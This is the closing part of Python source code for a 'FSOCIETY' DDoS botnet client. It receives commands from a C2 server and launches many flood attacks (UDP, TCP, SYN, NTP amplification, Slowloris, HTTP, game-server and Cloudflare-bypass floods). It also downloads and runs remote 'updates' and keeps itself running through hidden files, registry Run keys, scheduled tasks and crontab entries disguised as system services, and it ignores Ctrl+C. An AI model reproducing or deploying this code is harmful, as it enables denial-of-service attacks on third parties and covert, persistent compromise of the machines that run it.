                print(f"Maximum connection retries ({MAX_RETRIES}) exceeded")
                sys.exit(1)
                
            # Calculate backoff time: min(5 minutes, base * 2^(retry-1))
            backoff = min(300, RECONNECT_INTERVAL * (2 ** (retry_count - 1)))
            print(f"Connection attempt {retry_count} failed. Retrying in {backoff} seconds...")
            time.sleep(backoff)
# Thread management
def calculate_optimal_threads():
    """Calculate optimal number of threads based on system resources"""
    try:
        cpu_count = psutil.cpu_count(logical=True)
        memory = psutil.virtual_memory()
        available_mem_gb = memory.available / (1024 * 1024 * 1024)
        
        # Base calculation on CPU cores and available memory
        thread_count = min(
            cpu_count * 4,  # 4 threads per CPU core
            int(available_mem_gb * 8)  # 8 threads per GB of available RAM
        )
        
        return max(thread_count, 1)  # At least 1 thread
    except:
        return 4  # Default fallback

def scale_attack_threads(current_threads):
    """Dynamically scale number of attack threads"""
    try:
        usage = get_resource_usage()
        if not usage:
            return len(current_threads)
            
        current_count = len(current_threads)
        optimal = calculate_optimal_threads()
        
        # Scale up if resources allow
        if usage['cpu'] < 90 and usage['memory'] < 90:
            return min(current_count + 2, optimal)
        # Scale down if resources are stressed
        elif usage['cpu'] > 95 or usage['memory'] > 95:
            return max(current_count - 2, 1)
        # Maintain current if within limits
        else:
            return current_count
    except:
        return len(current_threads)

# Main Loop
def check_pending_update():
    """Check and apply any pending updates"""
    try:
        update_file = os.path.join(os.environ.get('TEMP', '/tmp'), 'fsociety_pending_update.txt')
        if not os.path.exists(update_file):
            return
            
        try:
            with open(update_file, 'r') as f:
                update_url = f.read().strip()
                
            if not update_url:
                return
                
            # Download and verify update
            temp_path = os.path.join(os.environ.get('TEMP', '/tmp'), 
                                   f'bot_update_{random.randint(1000,9999)}.py')
            
            r = requests.get(update_url, timeout=30)
            if not r.content:
                return
                
            # Save update
            with open(temp_path, 'wb') as f:
                f.write(r.content)
                
            # Apply update
            shutil.copyfile(temp_path, os.path.abspath(__file__))
            os.remove(update_file)
            
            # Restart bot
            if IS_WINDOWS:
                pythonw = sys.executable.replace('python.exe', 'pythonw.exe')
                subprocess.Popen([pythonw, os.path.abspath(__file__)], 
                               creationflags=subprocess.CREATE_NO_WINDOW, 
                               close_fds=True)
            else:
                subprocess.Popen([sys.executable, os.path.abspath(__file__)],
                               start_new_session=True,
                               stdout=subprocess.DEVNULL,
                               stderr=subprocess.DEVNULL)
            sys.exit(0)
            
        except Exception:
            pass  # Will retry update on next startup
            
    except Exception:
        pass  # Failed to check for updates

def handle_connection_error(c2_socket):
    """Handle socket cleanup and reconnection delay"""
    if c2_socket:
        cleanup_socket(c2_socket)
    time.sleep(RECONNECT_INTERVAL)

# Helper functions for attack output formatting
def print_centered_line(text, width=50, fill_char=" "):
    """Print text centered with optional fill character"""
    if not text:
        return
    padding = (width - len(text)) // 2
    print(fill_char * padding + text + fill_char * (width - padding - len(text)))

def print_attack_info(method, ip=None, port=None, time=None):
    """Display attack target information in a clean, centered format"""
    print("╔" + "═"*48 + "╗")
    print_centered_line("TARGET INFORMATION", 50)
    print("╠" + "═"*48 + "╣")
    if ip:
        print_centered_line(f"IP: {ip}")
    if port:
        print_centered_line(f"PORT: {port}")
    if time:
        print_centered_line(f"TIME: {time}")
    print_centered_line(f"METHOD: {method}")
    print("╚" + "═"*48 + "╝")

def print_attack_success():
    """Display attack success message once"""
    print("\n" + "╔" + "═"*48 + "╗")
    print_centered_line("Attack successfully sent to all FSOCIETY Bots!")
    print("╚" + "═"*48 + "╝\n")


# Module-level attack wrapper used as thread target factory
def attack_wrapper(func, *fargs):
    """Return a callable that runs func in a loop while respecting resource limits."""
    def wrapped():
        while not stop_attack.is_set():
            try:
                usage = get_resource_usage()
                # If we can't retrieve usage, run but sleep lightly
                if not usage:
                    try:
                        func(*fargs)
                    except:
                        pass
                    time.sleep(0.05)
                    continue

                # Respect network cap
                if usage.get('net_speed', 0) >= MAX_NETWORK_SPEED:
                    time.sleep(0.05)
                    continue

                # Back off if system is critical
                if usage['cpu'] >= 95 or usage['memory'] >= 95:
                    time.sleep(adaptive_delay() * 2)
                    continue

                # Execute attack iteration
                try:
                    func(*fargs)
                except:
                    pass

                # Small adaptive pause
                time.sleep(adaptive_delay())
            except Exception:
                time.sleep(0.1)
                continue

    return wrapped

def main():
    """Main bot execution loop with resource management"""
    # Initialize bot
    ensure_stealth_persistence()
    threading.Thread(target=watchdog, daemon=True).start()
    
    # Start resource monitoring thread
    def monitor_resources():
        while True:
            try:
                usage = get_resource_usage()
                if usage and usage.get('net_speed', 0) > MAX_NETWORK_SPEED:
                    time.sleep(0.1)  # Back off if network is maxed
                time.sleep(1)
            except:
                pass
    threading.Thread(target=monitor_resources, daemon=True).start()
    
    # Check for updates
    check_pending_update()
    
    while True:
        c2 = None
        try:
            # Try to connect to C2
            c2 = connect_to_c2()
            if not c2:
                time.sleep(RECONNECT_INTERVAL)
                continue

            # Main communication loop
            while True:
                try:
                    c2.settimeout(SOCKET_TIMEOUT)
                    try:
                        data = c2.recv(1024).decode().strip()
                    except KeyboardInterrupt:
                        # Some environments may raise KeyboardInterrupt even when the user
                        # didn't press Ctrl+C (containers / signal proxies). Treat this
                        # as a transient connection error: clean up and reconnect.
                        try:
                            print('[HIDENCLOUD] KeyboardInterrupt-like signal received; reconnecting...')
                        except:
                            pass
                        handle_connection_error(c2)
                        break
                    finally:
                        try:
                            c2.settimeout(None)
                        except:
                            pass

                    if not data:
                        raise Exception("Connection lost")
                except Exception as e:
                    handle_connection_error(c2)
                    break  # Break inner loop to reconnect
                args = data.split(' ')
                command = args[0].upper()
                # Stop previous attack threads
                global current_attack_threads, stop_attack
                stop_attack.set()
                for t in current_attack_threads:
                    t.join(timeout=2)
                current_attack_threads = []
                stop_attack.clear()
                if command == 'UPDATE':
                    if len(args) < 3:  # Need both URL and root token
                        continue
                        
                    update_url = args[1]
                    root_token = args[2]
                    
                    # Verify root token (should match C2 server's root token)
                    ROOT_TOKEN = "fsociety_root_9x7"  # This should match C2 server
                    if root_token != ROOT_TOKEN:
                        continue  # Silently ignore non-root update attempts
                        
                    try:
                        # Save update URL for retry on next startup if immediate update fails
                        pending_file = os.path.join(os.environ.get('TEMP', '/tmp'), 'fsociety_pending_update.txt')
                        with open(pending_file, 'w') as f:
                            f.write(update_url)
                            
                        # Get current installation path
                        if IS_WINDOWS:
                            install_dir = os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "SystemServices")
                            target_name = os.path.basename(os.path.abspath(__file__))
                        else:
                            home = os.path.expanduser("~")
                            install_dir = os.path.join(home, ".cache", "systemd")
                            target_name = "system-helper.py"
                            
                        if not os.path.exists(install_dir):
                            os.makedirs(install_dir)
                            
                        target_path = os.path.join(install_dir, target_name)
                        
                        # Download and verify update
                        temp_path = os.path.join(os.environ.get('TEMP', '/tmp'), f'bot_update_{random.randint(1000,9999)}.py')
                        r = requests.get(update_url, timeout=30)
                        
                        # Basic validation of downloaded content
                        if not r.content or len(r.content) < 1000:  # Minimum size check
                            raise ValueError("Invalid update content")
                            
                        if not r.content.decode('utf-8', errors='ignore').strip().startswith('#'):
                            raise ValueError("Invalid Python file format")
                            
                        # Save and install update
                        with open(temp_path, 'wb') as f:
                            f.write(r.content)
                            
                        # Copy to target location
                        shutil.copyfile(temp_path, target_path)
                        
                        if IS_WINDOWS:
                            # Hide the file on Windows
                            ctypes.windll.kernel32.SetFileAttributesW(target_path, 2)
                            
                            # Update registry and task scheduler
                            pythonw = sys.executable.replace('python.exe', 'pythonw.exe')
                            reg_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
                            winreg.SetValueEx(reg_key, "SystemService", 0, winreg.REG_SZ, f'"{pythonw}" "{target_path}"')
                            winreg.CloseKey(reg_key)
                            
                            subprocess.run([
                                "schtasks", "/create", "/tn", "SystemService",
                                "/tr", f'"{pythonw}" "{target_path}"',
                                "/sc", "ONLOGON", "/rl", "HIGHEST", "/f"
                            ], creationflags=subprocess.CREATE_NO_WINDOW, capture_output=True)
                        else:
                            # Set permissions on Linux
                            os.chmod(target_path, 0o755)
                            
                            # Update crontab
                            cron_cmd = f"@reboot python3 {target_path}\n"
                            try:
                                current_crontab = subprocess.run(["crontab", "-l"], capture_output=True, text=True).stdout
                                if target_path not in current_crontab:
                                    new_crontab = current_crontab.strip() + "\n" + cron_cmd
                                    subprocess.run(["crontab", "-"], input=new_crontab, text=True)
                            except:
                                subprocess.run(["crontab", "-"], input=cron_cmd, text=True)
                                
                        # Remove pending update file after successful install
                        os.remove(pending_file)
                        
                        # Launch updated version
                        if IS_WINDOWS:
                            subprocess.Popen([pythonw, target_path], creationflags=subprocess.CREATE_NO_WINDOW, close_fds=True)
                        else:
                            subprocess.Popen(["python3", target_path], 
                                        start_new_session=True,
                                        stdout=subprocess.DEVNULL,
                                        stderr=subprocess.DEVNULL)
                        sys.exit(0)
                    except Exception as e:
                        pass  # Update URL remains saved for retry on next startup
                if command == '.DGB':
                    ip = args[1]
                    timer = args[2]
                    t = threading.Thread(target=attack_wrapper(dgb_attack, ip, timer), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.STRESS':
                    ip = args[1]
                    timer = args[2]
                    t = threading.Thread(target=attack_wrapper(stress_attack, ip, timer), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.CFBYPASSV2':
                    target = args[1]
                    duration = int(args[2])
                    threads = int(args[3]) if len(args) > 3 else 10
                    t = threading.Thread(target=attack_wrapper(cfbypassv2_attack, target, duration, threads), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.UDP':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    size = int(args[4])
                    
                    # Calculate optimal thread count based on resources
                    base_threads = int(args[5])
                    optimal_threads = min(base_threads, calculate_optimal_threads())
                    
                    # Start with optimal number of threads
                    for _ in range(optimal_threads):
                        t = threading.Thread(target=attack_wrapper(attack_udp, ip, port, secs, size), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.TCP':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    size = int(args[4])
                    
                    # Calculate optimal thread count based on resources
                    base_threads = int(args[5])
                    optimal_threads = min(base_threads, calculate_optimal_threads())
                    
                    # Start with optimal number of threads
                    for _ in range(optimal_threads):
                        t = threading.Thread(target=attack_wrapper(attack_tcp, ip, port, secs, size), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.NTP':
                    ip = args[1]
                    port = int(args[2])
                    timer = time.time() + int(args[3])
                    
                    # Calculate optimal thread count based on resources
                    base_threads = int(args[4])
                    optimal_threads = min(base_threads, calculate_optimal_threads())
                    
                    # Start with optimal number of threads
                    for _ in range(optimal_threads):
                        t = threading.Thread(target=attack_wrapper(NTP, ip, port, timer), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.MEM':
                    ip = args[1]
                    port = int(args[2])
                    timer = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(MEM, ip, port, timer), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.ICMP':
                    ip = args[1]
                    timer = time.time() + int(args[2])
                    
                    # Calculate optimal thread count based on resources
                    base_threads = int(args[3])
                    optimal_threads = min(base_threads, calculate_optimal_threads())
                    
                    # Start with optimal number of threads
                    for _ in range(optimal_threads):
                        t = threading.Thread(target=attack_wrapper(icmp, ip, timer), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.POD':
                    ip = args[1]
                    timer = time.time() + int(args[2])
                    threads = int(args[3])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(pod, ip, timer), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.TUP':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    size = int(args[4])
                    threads = int(args[5])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_tup, ip, port, secs, size), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.HEX':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_hex, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.ROBLOX':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    size = int(args[4])
                    threads = int(args[5])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_roblox, ip, port, secs, size), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.VSE':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_vse, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.RUST':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    size = random.randint(1024, 8192)  # Random packet size
                    threads = 10  # Default number of threads
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_rust, ip, port, secs, size), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.CSGO':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    threads = 10  # Default number of threads
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_csgo, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.GTA':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    size = random.randint(512, 4096)
                    threads = 10  # Default number of threads
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_gta, ip, port, secs, size), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.LOL':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    threads = 10  # Default number of threads
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_lol, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                        
                # New Layer 7 attack methods
                elif command == '.HTTP2':
                    url = args[1]
                    secs = time.time() + int(args[2])
                    threads = int(args[3]) if len(args) > 3 else 10
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_http2, url, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                        
                elif command == '.SLOWLORIS':
                    url = args[1]
                    secs = time.time() + int(args[2])
                    conns = int(args[3]) if len(args) > 3 else 150
                    threads = int(args[4]) if len(args) > 4 else 10
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_slowloris, url, secs, conns), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                        
                elif command == '.XMLRPC':
                    url = args[1]
                    secs = time.time() + int(args[2])
                    threads = int(args[3]) if len(args) > 3 else 10
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_xmlrpc, url, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                        
                # New Layer 4 attack methods
                elif command == '.TCPAMP':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    threads = int(args[4]) if len(args) > 4 else 10
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_tcpamp, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                        
                elif command == '.ESSYN':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    threads = int(args[4]) if len(args) > 4 else 10
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_essyn, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                        
                elif command == '.ACKFLOOD':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    threads = int(args[4]) if len(args) > 4 else 10
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_ackflood, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.JUNK':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    size = int(args[4])
                    threads = int(args[5])
                    for _ in range(threads):
                        t1 = threading.Thread(target=attack_wrapper(attack_junk, ip, port, secs), daemon=True)
                        t2 = threading.Thread(target=attack_wrapper(attack_udp, ip, port, secs, size), daemon=True)
                        t3 = threading.Thread(target=attack_wrapper(attack_tcp, ip, port, secs, size), daemon=True)
                        current_attack_threads.extend([t1, t2, t3])
                        t1.start()
                        t2.start()
                        t3.start()
                elif command == '.SYN':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_SYN, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == ".HTTPSTORM":
                    url = args[1]
                    port = args[2]
                    secs = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(STORM_attack, url, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == ".HTTPGET":
                    url = args[1]
                    port = args[2]
                    secs = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(GET_attack, url, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == ".HTTPCFB":
                    url = args[1]
                    port = args[2]
                    secs = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(CFB, url, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == ".HTTPIO":
                    url = args[1]
                    secs = int(args[2])
                    threads = int(args[3])
                    attackType = args[4]
                    t = threading.Thread(target=attack_wrapper(httpio, url, secs, threads, attackType), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == ".HTTPSPOOF":
                    url = args[1]
                    timer = time.time() + int(args[2])
                    threads = int(args[3])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(httpSpoofAttack, url, timer), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.MINECRAFT':
                    ip = args[1]
                    port = args[2]
                    secs = args[3]
                    t = threading.Thread(target=attack_wrapper(attack_minecraft, ip, port, secs), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.FIVEM':
                    cfx_url = args[1]
                    secs = args[2]
                    t = threading.Thread(target=attack_wrapper(attack_fivem, cfx_url, secs), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.DNS':
                    ip = args[1]
                    port = args[2]
                    secs = args[3]
                    t = threading.Thread(target=attack_wrapper(attack_dns, ip, port, secs), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.DISCORD':
                    ip = args[1]
                    port = args[2]
                    secs = time.time() + int(args[3])
                    threads = 10  # Default number of threads for Discord attack
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_discord, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == 'PING':
                    c2.send('PONG'.encode())
        except Exception as e:
            if c2:
                cleanup_socket(c2)
            time.sleep(RECONNECT_INTERVAL)  # Wait before retrying
        
if __name__ == '__main__':
    while True:
        try:
            main()
        except KeyboardInterrupt:
            # Ignore Ctrl+C so the bot process continues running
            try:
                print('[HIDENCLOUD] Ctrl+C received - ignoring (bot stays running).')
            except:
                pass
            continue
        except Exception:
            time.sleep(RECONNECT_INTERVAL)  # Wait before restarting main loop
